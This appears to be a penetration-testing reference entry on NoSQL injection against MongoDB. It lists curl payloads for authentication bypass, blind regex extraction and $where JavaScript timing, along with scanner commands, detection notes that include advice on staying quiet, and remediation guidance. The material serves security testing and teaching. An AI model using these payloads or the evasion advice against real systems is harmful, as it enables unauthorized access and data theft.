---
id: WEB-NOSQLI
title: "NoSQL Injection"
category: web-application
attack: ["T1190"]
platforms: ["web"]
tags: ["nosqli", "mongodb", "injection", "auth-bypass"]
tools: ["nosqlmap", "burpsuite", "curl"]
risk: high
---
# NoSQL Injection

> **ATT&CK:** T1190 · **Category:** Web Application (VAPT) · **Platforms:** web · **OPSEC risk:** high

## Overview

NoSQL injection abuses databases such as MongoDB that accept query operators ($ne, $gt, $regex, $where) inside structured input. When an app passes unvalidated JSON or bracketed query parameters straight into a query, an attacker can bypass authentication, extract data character-by-character via regex inference, or run server-side JavaScript. It is common in Node/Express + MongoDB stacks and in REST APIs that trust client-supplied JSON types.

## Commands

```bash
# Auth bypass: $ne null makes the password comparison always true when input types are not validated.
curl -s https://<TARGET>/login -H "Content-Type: application/json" -d '{"username":"admin","password":{"$ne":null}}'
# Bracket notation: body parsers (qs/body-parser) turn user[$ne]=x into an object, injecting the operator without JSON.
curl -s https://<TARGET>/login --data "username[\$ne]=x&password[\$ne]=x"
# Blind extraction: vary the anchored prefix character-by-character; a successful login/redirect confirms the next secret character.
curl -s https://<TARGET>/login -H "Content-Type: application/json" -d '{"username":"admin","password":{"$regex":"^a"}}'
# Server-side JS injection: a uniform ~3s delay proves $where executes JavaScript (also via mapReduce on older/misconfigured MongoDB).
curl -s https://<TARGET>/search -H "Content-Type: application/json" -d '{"q":{"$where":"sleep(3000)"}}'
# NoSQLMap: set the target host/port/path interactively, then run the injection and auth-bypass modules against MongoDB/CouchDB endpoints.
python nosqlmap.py
# nosqli (Go) fuzzes GET/POST parameters for error-based and boolean MongoDB injection; use -r <request.txt> in place of -t to replay a Burp-saved request with a POST body.
nosqli scan -t "https://<TARGET>/search?q=test"
```

## Detection & OPSEC

Operator strings are distinctive: application/WAF logs and the MongoDB query log expose $ne, $gt, $regex, $where and [$ in parameters or JSON bodies, and modern WAFs ship NoSQLi signatures. Character-by-character regex extraction and timing attacks generate large volumes of near-identical authentication/search requests that resemble brute force and may trip rate-limiting, account-lockout, and auth-failure alerting. $where/sleep payloads spike CPU and latency, visible in APM metrics and the database profiler. Narrow to one confirmed parameter and throttle to stay quiet.

## Remediation

Validate and coerce input types server-side so credentials and query fields are always strings, never objects or arrays, and reject unexpected types. Sanitize keys to strip leading $ and . (e.g., express-mongo-sanitize / mongo-sanitize) and use an ODM such as Mongoose with a strict schema. Disable server-side JavaScript (mongod --noscripting or security.javascriptEnabled:false) to eliminate $where and mapReduce injection. Enforce parameterized query builders, least-privilege database users, and rate-limiting plus account lockout to blunt inference attacks.

## References

- https://portswigger.net/web-security/nosql-injection
- https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05.6-Testing_for_NoSQL_Injection
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/NoSQL%20Injection

